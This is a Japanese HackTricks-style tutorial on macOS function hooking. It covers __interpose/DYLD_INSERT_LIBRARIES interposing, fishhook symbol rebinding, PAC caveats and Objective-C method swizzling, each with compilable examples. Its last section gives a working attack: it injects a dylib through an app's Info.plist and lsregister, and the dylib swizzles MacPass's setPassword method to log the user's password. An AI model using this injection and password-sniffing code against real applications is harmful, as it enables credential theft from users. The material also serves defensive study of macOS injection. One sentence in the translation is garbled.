# <span class="translation-source-anchor" id="macos-function-hooking"></span>macOSの関数フック

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="function-interposing"></span>関数のインターポージング

**dylib**を作成し、**`__interpose` (`__DATA___interpose`)** セクション（または **`S_INTERPOSING`** フラグが付いたセクション）に、次を参照する**関数ポインター**のタプルを含めます。**元の**関数と**置き換え後の**関数。

次に、**`DYLD_INSERT_LIBRARIES`** を使ってdylibを**インジェクト**します（インターポージングはメインアプリの読み込み前に行う必要があります）。当然ながら、[**制限**は **`DYLD_INSERT_LIBRARIES`** の使用に適用され、ここでも同様です](macos-library-injection/index.html#check-restrictions)。

### <span class="translation-source-anchor" id="interpose-printf"></span>printfをインターポーズする

{{#tabs}}
{{#tab name="interpose.c"}}

```c:interpose.c" overflow="wrap
// gcc -dynamiclib interpose.c -o interpose.dylib
#include <stdio.h>
#include <stdarg.h>

int my_printf(const char *format, ...) {
    //va_list args;
    //va_start(args, format);
    //int ret = vprintf(format, args);
    //va_end(args);

    int ret = printf("Hello from interpose\n");
    return ret;
}

__attribute__((used)) static struct { const void *replacement; const void *replacee; } _interpose_printf
__attribute__ ((section ("__DATA,__interpose"))) = { (const void *)(unsigned long)&my_printf, (const void *)(unsigned long)&printf };
```

{{#endtab}}

{{#tab name="hello.c"}}

```c
//gcc hello.c -o hello
#include <stdio.h>

int main() {
    printf("Hello World!\n");
    return 0;
}
```

{{#endtab}}

{{#tab name="interpose2.c"}}

```c
// Just another way to define an interpose
// gcc -dynamiclib interpose2.c -o interpose2.dylib

#include <stdio.h>

#define DYLD_INTERPOSE(_replacement, _replacee) \
    __attribute__((used)) static struct { \
        const void* replacement; \
        const void* replacee; \
    } _interpose_##_replacee __attribute__ ((section("__DATA, __interpose"))) = { \
        (const void*) (unsigned long) &_replacement, \
        (const void*) (unsigned long) &_replacee \
    };

int my_printf(const char *format, ...)
{
    int ret = printf("Hello from interpose\n");
    return ret;
}

DYLD_INTERPOSE(my_printf,printf);
```

{{#endtab}}
{{#endtabs}}

```bash
DYLD_INSERT_LIBRARIES=./interpose.dylib ./hello
Hello from interpose

DYLD_INSERT_LIBRARIES=./interpose2.dylib ./hello
Hello from interpose
```

> [!WARNING]
> **`DYLD_PRINT_INTERPOSING`** 環境変数を使うと、インターポージングをデバッグし、その処理を出力できます。

また、**インターポージングはプロセスと読み込まれたライブラリの間で行われる**ため、共有ライブラリキャッシュには作用しない点にも注意してください。

### <span class="translation-source-anchor" id="dynamic-interposing"></span>動的インターポージング

現在では、関数 **`dyld_dynamic_interpose`** を使って、関数を動的にインターポーズすることもできます。これにより、関数を**実行時**に**プログラムから**インターポーズできます。**起動時**に行う必要はありません。

必要なのは、置き換える**関数と置き換え後の関数**の**タプル**を指定することだけです。

```c
struct dyld_interpose_tuple {
    const void* replacement;
    const void* replacee;
};
extern void dyld_dynamic_interpose(const struct mach_header* mh,
        const struct dyld_interpose_tuple array[], size_t count);
```

### <span class="translation-source-anchor" id="import-table-rebinding-fishhook-style"></span>インポートテーブルの再バインド（fishhook方式）

すでに**プロセス内で**コードを実行でき、対象を再起動せずに**インポートされたC関数**をフックしたい場合、よく使われる手法が**シンボルの再バインド**です（**`fishhook`** によって広く知られるようになりました）。

**`__interpose`** セクションを使う代わりに、この手法ではMach-Oメタデータ（`__LINKEDIT` -> 間接シンボルテーブル -> `__la_symbol_ptr` / `__nl_symbol_ptr`）をたどり、現在のイメージが使用する**インポートスロットを上書き**します。これは**すでに実行中の**プロセス内の関数や、**`rebind_symbols_image`** を使って**特定の1つのイメージだけ**の関数をフックするのに非常に便利です。<sup>[[2]](#references)</sup>

> [!TIP]
> これは、実際に**インポートポインター**を経由する呼び出しにのみ影響します。対象の関数が**同じイメージ内から直接呼び出される**場合、書き換え可能なインポートスロットがないため、この手法ではその呼び出し箇所を捉えられません。

```c
// clang -dynamiclib fishhook_demo.c fishhook.c -o fishhook_demo.dylib
#include <stdio.h>
#include <unistd.h>
#include "fishhook.h"

static int (*real_close)(int);

int hooked_close(int fd) {
    fprintf(stderr, "[+] close(%d)\n", fd);
    return real_close(fd);
}

__attribute__((constructor))
static void install(void) {
    struct rebinding rb = {"close", hooked_close, (void *)&real_close};
    rebind_symbols(&rb, 1);
}
```

```bash
DYLD_INSERT_LIBRARIES=./fishhook_demo.dylib ./hello
```

最近のmacOSでは、多くの再バインド対象が書き込み可能な **`__DATA`** ページ上にありません。通常、再バインダーはポインターをパッチする前に、**`__DATA_CONST`** を書き込み可能な状態に一時的に変更する必要があります。さらに、Apple Silicon / **`arm64e`** では、**`__AUTH_CONST.__auth_got`** に認証済みポインターや追加の間接参照があると想定してください。そのため、従来の遅延／非遅延シンボルポインターセクションだけを走査する再バインダーでは、一部の呼び出し箇所を見落とす可能性があります。<sup>[[3]](#references)</sup>

> [!CAUTION]
> **`arm64e`** ABIでは、多くの関数ポインターに**ポインター認証（PAC）** が使われます。Intelで機能していた無条件のポインター書き込みは、Apple Siliconでは呼び出し箇所を壊す可能性があります。独自の再バインダーやインラインフッカーを作成する場合は、**`<ptrauth.h>`** のヘルパー（**`ptrauth_sign_unauthenticated`** や **`ptrauth_auth_and_resign`** など）を使えるように準備し、**`arm64e`** ターゲットで必ずテストしてください。

**`__AUTH`**、**`__AUTH_CONST`**、**`__auth_got`** の詳細については、[こちらのページ](../macos-apps-inspecting-debugging-and-fuzzing/objects-in-memory.md)をご覧ください。

## <span class="translation-source-anchor" id="method-swizzling"></span>メソッドスウィズリング

Objective-Cでは、メソッドは次のように呼び出されます：**`[myClassInstance nameOfTheMethodFirstParam:param1 secondParam:param2]`**

**オブジェクト**、**メソッド**、**パラメーター**が必要です。メソッドが呼び出されると、関数 **`objc_msgSend`** を使って**メッセージが送信されます**：`int i = ((int (*)(id, SEL, NSString *, NSString *))objc_msgSend)(someObject, @selector(method1p1:p2:), value1, value2);`

オブジェクトは **`someObject`**、メソッドは **`@selector(method1p1:p2:)`**、引数は**value1**と**value2**です。

オブジェクトの構造をたどると、メソッドコードの**名前**と**ポインター**が**格納されている** **メソッドの配列**にたどり着くことができます。<sup>[[1]](#references)</sup>

> [!CAUTION]
> メソッドやクラスは名前に基づいてアクセスされるため、この情報はバイナリに格納されており、`otool -ov </path/bin>`または[`class-dump </path/bin>`](https://github.com/nygard/class-dump)で取得できることに注意してください。

### <span class="translation-source-anchor" id="accessing-the-raw-methods"></span>メソッドの生データへのアクセス

次の例のように、メソッド名、パラメーター数、アドレスなどの情報にアクセスできます。

```objectivec
// gcc -framework Foundation test.m -o test

#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

int main() {
    // Get class of the variable
    NSString* str = @"This is an example";
    Class strClass = [str class];
    NSLog(@"str's Class name: %s", class_getName(strClass));

    // Get parent class of a class
    Class strSuper = class_getSuperclass(strClass);
    NSLog(@"Superclass name: %@",NSStringFromClass(strSuper));

    // Get information about a method
    SEL sel = @selector(length);
    NSLog(@"Selector name: %@", NSStringFromSelector(sel));
    Method m = class_getInstanceMethod(strClass,sel);
    NSLog(@"Number of arguments: %d", method_getNumberOfArguments(m));
    NSLog(@"Implementation address: 0x%lx", (unsigned long)method_getImplementation(m));

    // Iterate through the class hierarchy
    NSLog(@"Listing methods:");
    Class currentClass = strClass;
    while (currentClass != NULL) {
        unsigned int inheritedMethodCount = 0;
        Method* inheritedMethods = class_copyMethodList(currentClass, &inheritedMethodCount);

        NSLog(@"Number of inherited methods in %s: %u", class_getName(currentClass), inheritedMethodCount);

        for (unsigned int i = 0; i < inheritedMethodCount; i++) {
            Method method = inheritedMethods[i];
            SEL selector = method_getName(method);
            const char* methodName = sel_getName(selector);
            unsigned long address = (unsigned long)method_getImplementation(m);
            NSLog(@"Inherited method name: %s (0x%lx)", methodName, address);
        }

        // Free the memory allocated by class_copyMethodList
        free(inheritedMethods);
        currentClass = class_getSuperclass(currentClass);
    }

    // Other ways to call uppercaseString method
    if([str respondsToSelector:@selector(uppercaseString)]) {
        NSString *uppercaseString = [str performSelector:@selector(uppercaseString)];
        NSLog(@"Uppercase string: %@", uppercaseString);
    }

    // Using objc_msgSend directly
    NSString *uppercaseString2 = ((NSString *(*)(id, SEL))objc_msgSend)(str, @selector(uppercaseString));
    NSLog(@"Uppercase string: %@", uppercaseString2);

    // Calling the address directly
    IMP imp = method_getImplementation(class_getInstanceMethod(strClass, @selector(uppercaseString))); // Get the function address
    NSString *(*callImp)(id,SEL) = (typeof(callImp))imp; // Generates a function capable to method from imp
    NSString *uppercaseString3 = callImp(str,@selector(uppercaseString)); // Call the method
    NSLog(@"Uppercase string: %@", uppercaseString3);

    return 0;
}
```

### <span class="translation-source-anchor" id="method-swizzling-with-method_exchangeimplementations"></span>method_exchangeImplementationsによるメソッドスウィズリング

関数 **`method_exchangeImplementations`** を使うと、ある関数の**実装**の**アドレス**を の**実装**を**もう一方の関数のものと**

> [!CAUTION]
> そのため、関数を呼び出すと、**もう一方の関数が実行されます**。

```objectivec
//gcc -framework Foundation swizzle_str.m -o swizzle_str

#import <Foundation/Foundation.h>
#import <objc/runtime.h>


// Create a new category for NSString with the method to execute
@interface NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (SwizzleString)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original method
    return [self swizzledSubstringFromIndex:from];
}

@end

int main(int argc, const char * argv[]) {
    // Perform method swizzling
    Method originalMethod = class_getInstanceMethod([NSString class], @selector(substringFromIndex:));
    Method swizzledMethod = class_getInstanceMethod([NSString class], @selector(swizzledSubstringFromIndex:));
    method_exchangeImplementations(originalMethod, swizzledMethod);

    // We changed the address of one method for the other
    // Now when the method substringFromIndex is called, what is really called is swizzledSubstringFromIndex
    // And when swizzledSubstringFromIndex is called, substringFromIndex is really called

    // Example usage
    NSString *myString = @"Hello, World!";
    NSString *subString = [myString substringFromIndex:7];
    NSLog(@"Substring: %@", subString);

    return 0;
}
```

> [!WARNING]
> この場合、**正規のメソッドの実装コード**が**メソッド**の**名前**を**検証**していると、このスウィズリングを **検出**し、実行を阻止する可能性があります。
>
> 次の手法にはこの制限がありません。

### <span class="translation-source-anchor" id="method-swizzling-with-method_setimplementation"></span>method_setImplementationによるメソッドスウィズリング

前述の方法は、2つのメソッドの実装を互いに入れ替えるため、少し変わっています。関数 **`method_setImplementation`** を使うと、**実装**を**別のメソッドのものに** **変更**できます。

新しい実装から元の実装を呼び出す場合は、上書きする前に**元の実装のアドレスを保存しておいてください**。後からそのアドレスを見つけるのは、はるかに難しくなります。

```objectivec
#import <Foundation/Foundation.h>
#import <objc/runtime.h>
#import <objc/message.h>

static IMP original_substringFromIndex = NULL;

@interface NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from;

@end

@implementation NSString (Swizzlestring)

- (NSString *)swizzledSubstringFromIndex:(NSUInteger)from {
    NSLog(@"Custom implementation of substringFromIndex:");

    // Call the original implementation using objc_msgSendSuper
    return ((NSString *(*)(id, SEL, NSUInteger))original_substringFromIndex)(self, _cmd, from);
}

@end

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        // Get the class of the target method
        Class stringClass = [NSString class];

        // Get the swizzled and original methods
        Method originalMethod = class_getInstanceMethod(stringClass, @selector(substringFromIndex:));

        // Get the function pointer to the swizzled method's implementation
        IMP swizzledIMP = method_getImplementation(class_getInstanceMethod(stringClass, @selector(swizzledSubstringFromIndex:)));

        // Swap the implementations
        // It return the now overwritten implementation of the original method to store it
        original_substringFromIndex = method_setImplementation(originalMethod, swizzledIMP);

        // Example usage
        NSString *myString = @"Hello, World!";
        NSString *subString = [myString substringFromIndex:7];
        NSLog(@"Substring: %@", subString);

        // Set the original implementation back
        method_setImplementation(originalMethod, original_substringFromIndex);

        return 0;
    }
}
```

## <span class="translation-source-anchor" id="hooking-attack-methodology"></span>フック攻撃の手法

このページでは、関数をフックするさまざまな方法について説明しました。ただし、いずれも**攻撃対象のプロセス内でコードを実行する**必要があります。

そのために最も簡単な手法は、環境変数を使って、または乗っ取りによって[Dyldを注入する](macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md)ことです。ただし、[Dylibプロセスインジェクション](macos-ipc-inter-process-communication/index.html#dylib-process-injection-via-task-port)でも実行できると思います。

ただし、どちらの方法も**保護されていない**バイナリ／プロセスに**限定されます**。各手法の制限については、それぞれを確認してください。

ただし、関数フッキング攻撃は非常に特化した手法であり、攻撃者は**プロセス内部から機密情報を盗み出す**ためにこれを行います（そうでなければ、単にプロセスインジェクション攻撃を行うでしょう）。また、この機密情報は、MacPassのようなユーザーがダウンロードしたアプリ内にある可能性があります。

そのため、攻撃者は脆弱性を見つけるか、アプリケーションの署名を取り除き、アプリケーションのInfo.plistを通じて **`DYLD_INSERT_LIBRARIES`** 環境変数を注入し、次のようなものを追加します。

```xml
<key>LSEnvironment</key>
<dict>
    <key>DYLD_INSERT_LIBRARIES</key>
    <string>/Applications/Application.app/Contents/malicious.dylib</string>
</dict>
```

次に、アプリケーションを**再登録**します。

```bash
/System/Library/Frameworks/CoreServices.framework/Frameworks/LaunchServices.framework/Support/lsregister -f /Applications/Application.app
```

そのライブラリに、パスワードやメッセージなどの情報を外部に持ち出すフッキングコードを追加します。

> [!CAUTION]
> なお、新しいバージョンのmacOSでは、アプリケーションのバイナリから**署名を取り除き**、そのアプリケーションが以前に実行されていた場合、macOSは以後**そのアプリケーションを実行しません**。

#### <span class="translation-source-anchor" id="library-example"></span>ライブラリの例

```objectivec
// gcc -dynamiclib -framework Foundation sniff.m -o sniff.dylib

// If you added env vars in the Info.plist don't forget to call lsregister as explained before

// Listen to the logs with something like:
// log stream --style syslog --predicate 'eventMessage CONTAINS[c] "Password"'

#include <Foundation/Foundation.h>
#import <objc/runtime.h>

// Here will be stored the real method (setPassword in this case) address
static IMP real_setPassword = NULL;

static BOOL custom_setPassword(id self, SEL _cmd, NSString* password, NSURL* keyFileURL)
{
    // Function that will log the password and call the original setPassword(pass, file_path) method
    NSLog(@"[+] Password is: %@", password);

    // After logging the password call the original method so nothing breaks.
    return ((BOOL (*)(id,SEL,NSString*, NSURL*))real_setPassword)(self, _cmd,  password, keyFileURL);
}

// Library constructor to execute
__attribute__((constructor))
static void customConstructor(int argc, const char **argv) {
    // Get the real method address to not lose it
    Class classMPDocument = NSClassFromString(@"MPDocument");
    Method real_Method = class_getInstanceMethod(classMPDocument, @selector(setPassword:keyFileURL:));

    // Make the original method setPassword call the fake implementation one
    IMP fake_IMP = (IMP)custom_setPassword;
    real_setPassword = method_setImplementation(real_Method, fake_IMP);
}
```

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [メソッドスウィズリング - NSHipster](https://nshipster.com/method-swizzling/)
- [2] [facebook/fishhook：Mach-Oバイナリ内のシンボルを動的に再バインドする処理を簡略化するライブラリ](https://github.com/facebook/fishhook)
- [3] [ポインター認証 — Clangドキュメント](https://clang.llvm.org/docs/PointerAuthentication.html)

{{#include ../../../banners/hacktricks-training.md}}


